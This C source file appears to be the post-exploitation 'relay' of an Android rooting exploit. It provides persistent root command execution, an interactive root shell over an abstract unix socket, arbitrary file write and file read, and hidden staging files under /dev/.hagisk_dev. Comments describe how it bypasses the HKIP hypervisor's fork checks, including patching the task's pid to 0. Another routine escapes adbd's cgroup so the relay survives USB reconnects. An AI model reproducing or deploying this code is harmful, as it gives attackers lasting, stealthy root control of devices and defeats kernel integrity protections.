/*
 * relay — root shell relay (blob/run/tty/hu-sock/cgroup).
 * Layer: relay.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#include "common.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#include "relay.h"

static pid_t hkip_safe_fork(void);

void relay_blob_service(struct relay_blob_shm *b, uint32_t *last, int *bfd) {
  if (b->req == *last) {
    return;
  }
  *last = b->req;
  uint32_t op = b->off;
  b->err = 0;
  if (op == 0xffffffffu) {
    if (*bfd >= 0) {
      close(*bfd);
      *bfd = -1;
    }
    char name[129];
    memset(name, 0, sizeof(name));
    for (int i = 0; i < 127; i++) {
      name[i] = b->name[i];
    }
    *bfd = open(name, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (*bfd < 0) {
      b->err = errno;
    }
  } else if (op == 0xfffffffdU) {
    if (*bfd >= 0) {
      close(*bfd);
      *bfd = -1;
    }
  } else {
    uint32_t l = b->len;
    if (l > sizeof(b->data)) {
      l = sizeof(b->data);
    }
    if (*bfd < 0) {
      b->err = EBADF;
    } else {
      ssize_t bw = pwrite(*bfd, (const void *)b->data, l, (off_t)op);
      if (bw != (ssize_t)l) {
        b->err = errno ? errno : EIO;
      }
    }
  }
  b->done = *last;
}

/* Run a shell line inside the relay (uid 0, u:r:shell:s0) and return its
 * output + exit status through the shared page. */
void relay_run_service(struct relay_blob_shm *b, uint32_t *last) {
  if (b->run_req == *last) {
    return;
  }
  *last = b->run_req;
  char cmd[512];
  memset(cmd, 0, sizeof(cmd));
  for (int i = 0; i < 511; i++) {
    cmd[i] = b->run_cmd[i];
  }
  b->run_rc = 127;
  b->run_len = 0;
  int pf[2];
  if (pipe(pf) == 0) {
    pid_t c = hkip_safe_fork();
    if (c == 0) {
      dup2(pf[1], STDOUT_FILENO);
      dup2(pf[1], STDERR_FILENO);
      close(pf[0]);
      close(pf[1]);
      /* safe_fork 后 child uid=2000：自己 setresuid(0) 走合法 HKIP enroll */
      (void)syscall(SYS_setresuid, 0, 0, 0);
      execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
      _exit(127);
    }
    close(pf[1]);
    uint32_t total = 0;
    char buf[512];
    for (;;) {
      ssize_t r = read(pf[0], buf, sizeof(buf));
      if (r <= 0) {
        break;
      }
      if (total < sizeof(b->run_out)) {
        uint32_t n = (uint32_t)r;
        if (n > sizeof(b->run_out) - total) {
          n = (uint32_t)(sizeof(b->run_out) - total);
        }
        memcpy((void *)((char *)b->run_out + total), buf, n);
        total += n;
      }
    }
    close(pf[0]);
    int st = 0;
    waitpid(c, &st, 0);
    b->run_rc = (st >> 8) & 0xff;
    b->run_len = total;
  }
  b->run_done = *last;
}

/* ---- interactive root shell over a pty ---------------------------------- */

#ifndef TIOCSCTTY
#define TIOCSCTTY 0x540E
#endif
#ifndef TIOCSWINSZ
#define TIOCSWINSZ 0x5414
#endif
#ifndef TIOCSPTLCK
#define TIOCSPTLCK 0x40045431
#endif

#define HU_IN "/dev/.hagisk_dev/hu.in"
#define HU_OUT "/dev/.hagisk_dev/hu.out"
#define HU_WIN "/dev/.hagisk_dev/hu.win"
#define HU_CTL "/dev/.hagisk_dev/hu.ctl"
#define HU_EXIT "/dev/.hagisk_dev/hu.exit"

static void tty_stop(struct relay_tty *t) {
  if (t->master >= 0) {
    close(t->master);
    t->master = -1;
  }
  if (t->child > 0) {
    kill(t->child, SIGKILL);
    waitpid(t->child, NULL, 0);
    t->child = -1;
  }
  if (t->outfd >= 0) {
    close(t->outfd);
    t->outfd = -1;
  }
  t->active = 0;
}

static void tty_write_exit(unsigned long long nonce, int rc) {
  int f = open(HU_EXIT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (f < 0) {
    return;
  }
  char b[64];
  int n = snprintf(b, sizeof(b), "%llu %d\n", nonce, rc);
  ssize_t w = write(f, b, (size_t)n);
  (void)w;
  close(f);
}

static void hu_set_root_env(void) {
  setenv("PATH",
         "/dev/.hagisk_dev:"
         "/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:"
         "/apex/com.android.virt/bin:/system_ext/bin:/system/bin:/system/xbin:"
         "/odm/bin:/vendor/bin:/vendor/xbin",
         1);
  setenv("HOME", "/dev/.hagisk_dev", 1);
  setenv("USER", "root", 1);
  setenv("LOGNAME", "root", 1);
}

#define HU_ABSTRACT_SOCK "wlz_hu_v3"

/* ★★ 2026-11-29 LIO 关键修复（HKIP_SAFEFORK=1 启用）：
 * uid=0 进程 fork 必 panic 的绕过。
 * 根因（hkip_init_task @0x120449dc 反汇编 + 真机多轮 panic）：
 *   fork 时 child 的 uid==0（或 euid/suid==0）则内核 HVC 设【child pid】位，
 *   LIO EL2 拒绝 -> brk #0x800 BUG -> kernel_panic,init。
 * 绕过：fork 前临时降权 2000（child 期望位=0 -> 不调 HVC），fork 后恢复；
 * child 若需 root 自己 setresuid(0)（commit -> 对当前 pid 的 HVC 合法）。 */
static pid_t hkip_safe_fork(void) {
  if (getenv("HKIP_SAFEFORK") == NULL) {
    return fork();
  }
  uid_t cur = getuid();
  if (cur == 0) {
    (void)syscall(SYS_setresuid, 2000, 2000, 2000);
  }
  pid_t c = fork();
  if (cur == 0) {
    (void)syscall(SYS_setresuid, 0, 0, 0);
  }
  return c;
}

int hu_sock_init(void) {
  int s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (s < 0) {
    return -1;
  }
  /* Abstract-socket name takeover: with SO_REUSEADDR a bind() to a name that
   * is already bound REPLACES the old listener, so a re-run of the exploit
   * cleanly supersedes a previous relay instead of failing with EADDRINUSE. */
  int one = 1;
  setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
  int flags = fcntl(s, F_GETFL, 0);
  if (flags >= 0) {
    fcntl(s, F_SETFL, flags | O_NONBLOCK);
  }
  struct sockaddr_un sun;
  memset(&sun, 0, sizeof(sun));
  sun.sun_family = AF_UNIX;
  sun.sun_path[0] = 0;
  const char *name = HU_ABSTRACT_SOCK;
  size_t namelen = strlen(name);
  memcpy(sun.sun_path + 1, name, namelen);
  socklen_t len = (socklen_t)(sizeof(sa_family_t) + 1 + namelen);
  if (bind(s, (struct sockaddr *)&sun, len) < 0) {
    close(s);
    return -1;
  }
  if (listen(s, 8) < 0) {
    close(s);
    return -1;
  }
  return s;
}

static void hu_dbg_mark(int fd, const char *s);

static void hu_sock_handle_tty(int cfd, uint16_t rows, uint16_t cols) {
  int m = open("/dev/ptmx", O_RDWR | O_NOCTTY);
  if (m < 0) {
    hu_dbg_mark(cfd, "p0");
    close(cfd);
    _exit(1);
  }
  hu_dbg_mark(cfd, "H");
  int zero = 0;
  if (ioctl(m, TIOCSPTLCK, &zero) != 0) {
    close(m);
    close(cfd);
    _exit(1);
  }
  const char *sn = ptsname(m);
  if (!sn) {
    close(m);
    close(cfd);
    _exit(1);
  }
  int s = open(sn, O_RDWR | O_NOCTTY);
  if (s < 0) {
    close(m);
    close(cfd);
    _exit(1);
  }
  struct winsize ws;
  memset(&ws, 0, sizeof(ws));
  ws.ws_row = rows > 0 ? rows : 24;
  ws.ws_col = cols > 0 ? cols : 80;
  ioctl(m, TIOCSWINSZ, &ws);

  pid_t sh_pid = hkip_safe_fork();
  if (sh_pid == 0) {
    setsid();
    ioctl(s, TIOCSCTTY, 0);
    dup2(s, 0);
    dup2(s, 1);
    dup2(s, 2);
    if (s > 2)
      close(s);
    close(m);
    close(cfd);
    int ef = open("/proc/self/attr/exec", O_WRONLY);
    if (ef >= 0) {
      write(ef, "\n", 1);
      close(ef);
    }
    gid_t grps[3] = {0, 1000, 2000};
    setgroups(3, grps);
    setresgid(0, 0, 0);
    setresuid(0, 0, 0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-i", (char *)NULL);
    execl("/system/bin/toybox", "sh", "-i", (char *)NULL);
    dprintf(2, "hu: execl /system/bin/sh -i failed: %s (errno %d)\n", strerror(errno),
            errno);
    _exit(127);
  }
  close(s);

  /* Send handshake ready 'R' */
  ssize_t wr = write(cfd, "R", 1);
  (void)wr;

  /* Bidirectional forwarding between cfd and m */
  struct pollfd pfds[2];
  pfds[0].fd = cfd;
  pfds[0].events = POLLIN;
  pfds[1].fd = m;
  pfds[1].events = POLLIN;

  char buf[4096];
  for (;;) {
    pfds[0].revents = 0;
    pfds[1].revents = 0;
    int pr = poll(pfds, 2, 1000);
    if (pr < 0) {
      if (errno == EINTR)
        continue;
      break;
    }
    if (pr == 0) {
      int st;
      if (waitpid(sh_pid, &st, WNOHANG) == sh_pid) {
        break;
      }
      continue;
    }
    if (pfds[0].revents & POLLIN) {
      ssize_t n = read(cfd, buf, sizeof(buf));
      if (n <= 0)
        break;
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(m, buf + off, (size_t)(n - off));
        if (w <= 0)
          break;
        off += w;
      }
    }
    if (pfds[1].revents & POLLIN) {
      ssize_t n = read(m, buf, sizeof(buf));
      if (n <= 0)
        break;
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(cfd, buf + off, (size_t)(n - off));
        if (w <= 0)
          break;
        off += w;
      }
    }
    if (pfds[0].revents & (POLLHUP | POLLERR | POLLNVAL)) {
      break;
    }
    if (pfds[1].revents & (POLLHUP | POLLERR | POLLNVAL)) {
      break;
    }
  }
  kill(sh_pid, SIGHUP);
  close(m);
  close(cfd);
  waitpid(sh_pid, NULL, 0);
  _exit(0);
}

static void hu_dbg_mark(int fd, const char *s);

/* Commands the init-domain relay answers WITHOUT execve:
 *   @cat P   : open+read P in the CURRENT real domain (init can read
 *              /proc/cmdline, block devices, /data, ...). */
static int hu_native_cmd(int cfd, const char *cmd) {
  while (*cmd == ' ')
    cmd++;
  if (strncmp(cmd, "@cat ", 5) == 0) {
    const char *p = cmd + 5;
    while (*p == ' ')
      p++;
    int f = open(p, O_RDONLY);
    if (f < 0) {
      dprintf(cfd, "CATERR %s: %s\n", p, strerror(errno));
      return 1;
    }
    char rb[2048];
    ssize_t n;
    while ((n = read(f, rb, sizeof(rb))) > 0) {
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(cfd, rb + off, (size_t)(n - off));
        if (w <= 0)
          break;
        off += w;
      }
    }
    close(f);
    dprintf(cfd, "\nCATDONE\n");
    return 1;
  }
  return 0;
}

static void hu_sock_handle_cmd(int cfd, uint32_t len, const char *cmd) {
  if (hu_native_cmd(cfd, cmd)) {
    hu_dbg_mark(cfd, "N");
    close(cfd);
    _exit(0);
  }
  int pfd[2];
  if (pipe(pfd) != 0) {
    dprintf(cfd, "hu: pipe failed: %s\n", strerror(errno));
    close(cfd);
    _exit(1);
  }
  pid_t sh_pid = hkip_safe_fork();
  if (sh_pid == 0) {
    close(pfd[0]);
    int devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0) {
      dup2(devnull, 0);
      if (devnull != 0)
        close(devnull);
    }
    dup2(pfd[1], 1);
    dup2(pfd[1], 2);
    close(pfd[1]);
    close(cfd);
    DIR *d = opendir("/proc/self/fd");
    if (d) {
      int dfd = dirfd(d);
      struct dirent *de;
      while ((de = readdir(d))) {
        if (de->d_name[0] == '.')
          continue;
        int fn = atoi(de->d_name);
        if (fn > 2 && fn != dfd) {
          close(fn);
        }
      }
      closedir(d);
    }
    int ef = open("/proc/self/attr/exec", O_WRONLY);
    if (ef >= 0) {
      write(ef, "\n", 1);
      close(ef);
    }
    gid_t grps[3] = {0, 1000, 2000};
    setgroups(3, grps);
    setresgid(0, 0, 0);
    setresuid(0, 0, 0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
    execl("/system/bin/toybox", "sh", "-c", cmd, (char *)NULL);
    dprintf(2, "hu: execl /system/bin/sh failed: %s (errno %d)\n", strerror(errno),
            errno);
    _exit(127);
  }
  close(pfd[1]);
  char buf[4096];
  ssize_t r;
  while ((r = read(pfd[0], buf, sizeof(buf))) > 0) {
    ssize_t off = 0;
    while (off < r) {
      ssize_t w = write(cfd, buf + off, (size_t)(r - off));
      if (w <= 0)
        break;
      off += w;
    }
  }
  close(pfd[0]);
  int st = 0;
  waitpid(sh_pid, &st, 0);
  if (WIFSIGNALED(st)) {
    dprintf(cfd, "hu: sh_pid killed sig=%d\n", WTERMSIG(st));
  }
  close(cfd);
  _exit(0);
}

static void hu_dbg_mark(int fd, const char *s) {
  static int on = -1;
  if (on < 0) {
    on = getenv("HU_DBG") ? 1 : 0;
  }
  if (on && fd >= 0) {
    ssize_t w = write(fd, s, strlen(s));
    (void)w;
  }
}

/* Move this task out of the adbd service cgroup.
 *
 * On every USB reconfiguration init stops adbd with
 * killProcessGroup(uid, adbd_pid), which SIGKILLs the whole
 * /sys/fs/cgroup/uid_<uid>/pid_<adbd> subtree -- including a relay that only
 * called setsid().  init itself lives in the root cgroup, and the root cgroup
 * is not part of that subtree, so migrating there keeps the relay (and every
 * accepted connection child) alive across unplug/replug. */
int cgroup_escape_self(void) {
  char pidbuf[16];
  int n = snprintf(pidbuf, sizeof(pidbuf), "%d", getpid());
  if (n <= 0 || n >= (int)sizeof(pidbuf))
    return 0;
  int fd = open("/sys/fs/cgroup/cgroup.procs", O_WRONLY | O_CLOEXEC);
  if (fd < 0)
    return 0;
  ssize_t w = write(fd, pidbuf, (size_t)n);
  int err = errno;
  close(fd);
  if (w == n) {
    return 1;
  }
  errno = err;
  return 0;
}

void hu_sock_pump(int srv_fd) {
  if (srv_fd < 0)
    return;
  for (;;) {
    int cfd = accept(srv_fd, NULL, NULL);
    if (cfd < 0) {
      break;
    }
    pid_t sess_pid = hkip_safe_fork();
    if (sess_pid == 0) {
      close(srv_fd);
      hu_dbg_mark(cfd, "S");
      char mode = 0;
      if (read(cfd, &mode, 1) != 1) {
        dprintf(cfd, "hu: e1 errno=%d\n", errno);
        close(cfd);
        _exit(1);
      }
      hu_dbg_mark(cfd, "M");
      if (mode == 'T') {
        uint16_t ws[2] = {24, 80};
        if (read(cfd, ws, sizeof(ws)) != (ssize_t)sizeof(ws)) {
          ws[0] = 24;
          ws[1] = 80;
        }
        hu_dbg_mark(cfd, "T");
        hu_sock_handle_tty(cfd, ws[0], ws[1]);
      } else if (mode == 'C') {
        uint32_t len = 0;
        if (read(cfd, &len, sizeof(len)) != (ssize_t)sizeof(len) || len > 65536) {
          hu_dbg_mark(cfd, "e2:");
          close(cfd);
          _exit(1);
        }
        hu_dbg_mark(cfd, "L");
        char *cmd = malloc(len + 1);
        if (!cmd) {
          close(cfd);
          _exit(1);
        }
        size_t off = 0;
        while (off < len) {
          ssize_t r = read(cfd, cmd + off, len - off);
          if (r <= 0)
            break;
          off += (size_t)r;
        }
        cmd[off] = 0;
        hu_dbg_mark(cfd, "K");
        hu_sock_handle_cmd(cfd, len, cmd);
      } else {
        hu_dbg_mark(cfd, "e0:");
      }
      close(cfd);
      _exit(0);
    }
    close(cfd);
  }
}

/* Spawn `/system/bin/sh -i` (uid 0, u:r:shell:s0) on a fresh pty. */
static void tty_start(struct relay_tty *t, unsigned long long nonce, int rows, int cols) {
  tty_stop(t);
  int m = open("/dev/ptmx", O_RDWR | O_NOCTTY);
  if (m < 0) {
    return;
  }
  int zero = 0;
  if (ioctl(m, TIOCSPTLCK, &zero) != 0) {
    close(m);
    return;
  }
  const char *sn = ptsname(m);
  if (!sn) {
    close(m);
    return;
  }
  int s = open(sn, O_RDWR | O_NOCTTY);
  if (s < 0) {
    close(m);
    return;
  }
  struct winsize ws;
  memset(&ws, 0, sizeof(ws));
  ws.ws_row = rows > 0 ? (unsigned short)rows : 24;
  ws.ws_col = cols > 0 ? (unsigned short)cols : 80;
  ioctl(m, TIOCSWINSZ, &ws);
  int of = open(HU_OUT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (of < 0) {
    close(s);
    close(m);
    return;
  }
  fchmod(of, 0666);
  /* Do NOT truncate hu.in here: the client truncates it before sending
   * "start", and truncating now would drop keystrokes typed in between. */
  int ex = open(HU_EXIT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (ex >= 0) {
    fchmod(ex, 0666);
    close(ex);
  }
  pid_t c = hkip_safe_fork();
  if (c == 0) {
    setsid();
    ioctl(s, TIOCSCTTY, 0);
    dup2(s, 0);
    dup2(s, 1);
    dup2(s, 2);
    if (s > 2) {
      close(s);
    }
    close(m);
    setgroups(0, NULL);
    setgid(0);
    setuid(0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-i", (char *)NULL);
    _exit(127);
  }
  close(s);
  fcntl(m, F_SETFL, O_NONBLOCK);
  t->master = m;
  t->child = c;
  t->outfd = of;
  t->in_pos = 0;
  t->nonce = nonce;
  t->rows = ws.ws_row;
  t->cols = ws.ws_col;
  t->active = 1;
}

/* Move bytes between the pty and the hu.* files; handle start/stop/win/exit. */
void tty_pump(struct relay_tty *t) {
  char b[4096];
  char cb[128];
  int cf = open(HU_CTL, O_RDONLY);
  if (cf >= 0) {
    ssize_t n = read(cf, cb, sizeof(cb) - 1);
    close(cf);
    size_t cn = n > 0 ? (size_t)n : 0;
    cb[cn] = 0;
    if (strncmp(cb, "start", 5) == 0) {
      unsigned long long nonce = 0;
      int r = 0, c = 0;
      if (sscanf(cb, "start %llu %d %d", &nonce, &r, &c) == 3 && nonce &&
          nonce != t->nonce) {
        tty_start(t, nonce, r, c);
        return;
      }
    } else if (strncmp(cb, "stop", 4) == 0) {
      if (t->active) {
        tty_stop(t);
      }
      return;
    }
  }
  if (!t->active) {
    return;
  }
  for (;;) {
    ssize_t r = read(t->master, b, sizeof(b));
    if (r > 0) {
      if (t->outfd >= 0) {
        ssize_t w = write(t->outfd, b, (size_t)r);
        (void)w;
      }
      continue;
    }
    if (r < 0 && (errno == EAGAIN || errno == EINTR)) {
      break;
    }
    break;
  }
  struct stat st;
  if (stat(HU_IN, &st) == 0) {
    if (st.st_size < t->in_pos) {
      t->in_pos = st.st_size;
    }
    if (st.st_size > t->in_pos) {
      int f = open(HU_IN, O_RDONLY);
      if (f >= 0) {
        for (;;) {
          ssize_t n = pread(f, b, sizeof(b), (off_t)t->in_pos);
          if (n <= 0) {
            break;
          }
          ssize_t off = 0;
          while (off < n) {
            ssize_t w = write(t->master, b + off, (size_t)(n - off));
            if (w <= 0) {
              break;
            }
            off += w;
          }
          t->in_pos += n;
          if ((long)st.st_size <= t->in_pos) {
            break;
          }
        }
        close(f);
      }
    }
  }
  int wf = open(HU_WIN, O_RDONLY);
  if (wf >= 0) {
    ssize_t n = read(wf, b, sizeof(b) - 1);
    close(wf);
    if (n > 0) {
      b[n] = 0;
      int r = 0, c = 0;
      if (sscanf(b, "%d %d", &r, &c) == 2 && r > 0 && c > 0 &&
          (r != t->rows || c != t->cols)) {
        struct winsize ws;
        memset(&ws, 0, sizeof(ws));
        ws.ws_row = (unsigned short)r;
        ws.ws_col = (unsigned short)c;
        ioctl(t->master, TIOCSWINSZ, &ws);
        t->rows = r;
        t->cols = c;
      }
    }
  }
  int stt = 0;
  pid_t w = waitpid(t->child, &stt, WNOHANG);
  if (w == t->child) {
    /* Drain anything still buffered in the pty before announcing exit. */
    for (;;) {
      ssize_t r = read(t->master, b, sizeof(b));
      if (r > 0) {
        if (t->outfd >= 0) {
          ssize_t wr = write(t->outfd, b, (size_t)r);
          (void)wr;
        }
        continue;
      }
      break;
    }
    tty_write_exit(t->nonce, (stt >> 8) & 0xff);
    if (t->master >= 0) {
      close(t->master);
      t->master = -1;
    }
    if (t->outfd >= 0) {
      close(t->outfd);
      t->outfd = -1;
    }
    t->active = 0;
    t->child = -1;
  }
}

/* ---- gid-0 root shell -------------------------------------------------- *
 * HKIP evaluates the *parent's* creds in copy_process() (hkip_check_xid_root)
 * before hkip_init_task() enrolls the child's bits, so a live process with
 * gid==0 but an unset gid bit is killed before it can ever exec or fork.
 * The enrollment itself is an HHEE HVC the hypervisor accepts for any caller
 * (see the Taszk HHEE article) — kernel threads with init_cred (gid 0) are
 * enrolled this way on every fork, which is why the system boots at all.
 *
 * hkip_get_task_bit() short-circuits on task_pid_nr(current)==0 and returns
 * the caller-supplied default (true), and hkip_set_task_bit() skips pid 0
 * entirely.  So: patch our own task->pid to 0, zero the gid family in our
 * cred, then fork.  The fork check now passes, and hkip_init_task() sets the
 * gid bit on the fresh child through the normal kernel path.  The child execs
 * the shell with a real pid, gid 0 and an enrolled bit.
 */